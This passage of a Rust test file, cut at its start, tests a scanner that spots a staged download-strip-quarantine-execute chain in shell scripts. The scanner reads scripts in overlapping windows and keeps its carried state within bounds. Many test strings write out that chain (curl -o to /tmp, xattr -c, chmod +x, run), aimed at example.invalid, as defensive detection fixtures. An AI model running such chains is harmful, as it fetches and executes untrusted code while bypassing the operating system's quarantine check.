    assert_eq!(weight_of(&hits), 10);
    assert_eq!(hits.target, "/tmp/helper");
    let hits = stream(&[
        "cd /tmp\n".into(),
        filler(),
        "curl -o y https://example.invalid/y\nxattr -c y\n".into(),
        filler(),
        "chmod +x y\n./y\n".into(),
    ]);
    assert_eq!(weight_of(&hits), 15);
}

/// Window order does not matter: chmod and run may precede the download,
/// and an assignment behind `&&` still applies later.
#[test]
fn windows_any_order() {
    let hits = stream(&[
        "chmod +x /tmp/x\n/tmp/x\n".into(),
        filler(),
        "curl -o /tmp/x https://example.invalid/x\nxattr -c /tmp/x\n".into(),
    ]);
    assert_eq!(weight_of(&hits), 15);
    let hits = stream(&[
        "true && STAGE=/tmp/h\n(cd /tmp; true)\n".into(),
        filler(),
        "curl -o $STAGE U\nxattr -c $STAGE\nchmod +x $STAGE\n$STAGE\n".into(),
    ]);
    assert_eq!(weight_of(&hits), 15);
}

/// A line cut at a window edge is skipped, so a run with arguments split
/// after its path is not read as one with none.
#[test]
fn windows_edge_lines() {
    let head = "curl -o /tmp/x U\nxattr -c /tmp/x\nchmod +x /tmp/x\n";
    let mut hits = StripHits::default();
    scan(format!("{head}/tmp/x ").as_bytes(), true, false, &mut hits);
    assert_eq!(weight_of(&hits), 0);
    assert!(hits.state.runs.is_empty());
    // The overlap replays the line whole at the start of the next window.
    scan(b"cut\n/tmp/x --go\n", false, true, &mut hits);
    assert_eq!(weight_of(&hits), 10);
    // A non-first window starts after its first newline.
    let mut hits = StripHits::default();
    scan(b"/tmp/hel\nxattr -c /tmp/x\n", false, true, &mut hits);
    assert_eq!(hits.state.strips, vec!["/tmp/x".to_string()]);
    assert_eq!(whole_lines(b"abc", false, true), b"abc");
    assert_eq!(whole_lines(b"abc", true, false), b"abc");
    assert_eq!(whole_lines(b"a\nb\nc", false, false), b"b\n");
}

/// A line longer than the overlap is never seen whole, so its edge
/// segments are kept: a chain on one such line still matches.
#[test]
fn windows_long_line() {
    let long = "true; ".repeat(STREAM_OVERLAP / 6 + 10);
    let w1 = format!("echo a\ncurl -o /tmp/x U; xattr -c /tmp/x; chmod +x /tmp/x; {long}");
    let w2 = format!("{long}/tmp/x\n");
    let mut hits = StripHits::default();
    scan(w1.as_bytes(), true, false, &mut hits);
    scan(w2.as_bytes(), false, true, &mut hits);
    assert_eq!(weight_of(&hits), 15);
    assert_eq!(whole_lines(long.as_bytes(), false, false), long.as_bytes());
}

/// Unrelated absolute commands do not crowd the lists; ones that could
/// pair are kept.
#[test]
fn runs_filtered() {
    let mut chain = Chain::default();
    run_text("/tmp/a\n./b\n$C/d\n/opt/e\n", 0, &mut chain);
    let runs: Vec<&str> = chain.runs.iter().map(|(r, _)| r.as_str()).collect();
    assert_eq!(runs, ["/tmp/a", "b", "$C/d"]);
}

/// The overlap replays steps; they are not tracked twice.
#[test]
fn windows_overlap() {
    let w = format!("{CHAIN}/tmp/x\n");
    let hits = stream(&[w.clone(), w.clone(), w]);
    assert_eq!(hits.state.downloads.len(), 1);
    assert_eq!(hits.state.runs.len(), 1);
    assert_eq!(weight_of(&hits), 15);
}

/// Past `MAX_TRACKED` the oldest entry goes, and that is reported as lost.
#[test]
fn state_cap() {
    let junk = |from: usize, n: usize| -> String {
        (from..from + n)
            .map(|i| format!("curl -o /tmp/j{i} https://example.invalid/j\n"))
            .collect()
    };
    let hits = stream(&[junk(0, MAX_TRACKED), junk(MAX_TRACKED, 10)]);
    assert_eq!(hits.state.downloads.len(), MAX_TRACKED);
    assert_eq!(hits.state.downloads[0], "/tmp/j10");
    assert!(hits.lost());
    // Many distinct relative strips before any download are not lost steps.
    let strips: String = (0..MAX_TRACKED + 5)
        .map(|i| format!("xattr -c s{i}\n"))
        .collect();
    let hits = stream(&[strips]);
    assert_eq!(hits.state.strips.len(), MAX_TRACKED);
    assert!(!hits.lost());
    // A path past `MAX_ENTRY` is not stored.
    let long = format!("curl -o /tmp/{} U\n", "a".repeat(MAX_ENTRY));
    let hits = stream(&[long]);
    assert!(hits.state.downloads.is_empty());
    assert!(hits.lost());
}

/// Carried state never exceeds its bound, however much a script feeds it.
#[test]
fn state_bound() {
    let mut hits = StripHits::default();
    for round in 0..20 {
        let w: String = (0..MAX_TRACKED)
            .map(|i| {
                let p = format!("/tmp/{round}-{i}-{}", "p".repeat(900));
                format!("curl -o {p} U\nxattr -c {p}\nchmod +x {p}\n{p}\n")
            })
            .collect();
        scan(w.as_bytes(), false, false, &mut hits);
    }
    let s = &hits.state;
    for n in [
        s.downloads.len(),
        s.strips.len(),
        s.chmods.len(),
        s.runs.len(),
    ] {
        assert!(n <= MAX_TRACKED);
    }
    let bytes: usize = s
        .downloads
        .iter()
        .chain(&s.strips)
        .chain(&s.chmods)
        .map(String::len)
        .sum::<usize>()
        + s.runs.iter().map(|(r, _)| r.len()).sum::<usize>();
    assert!(bytes <= 4 * MAX_TRACKED * MAX_ENTRY);
    assert!(hits.lost());
}

/// `best_match` and the rule rely on `RunArgs`'s declaration order.
#[test]
fn no_args_outranks_args() {
    assert!(RunArgs::Without > RunArgs::With);
}
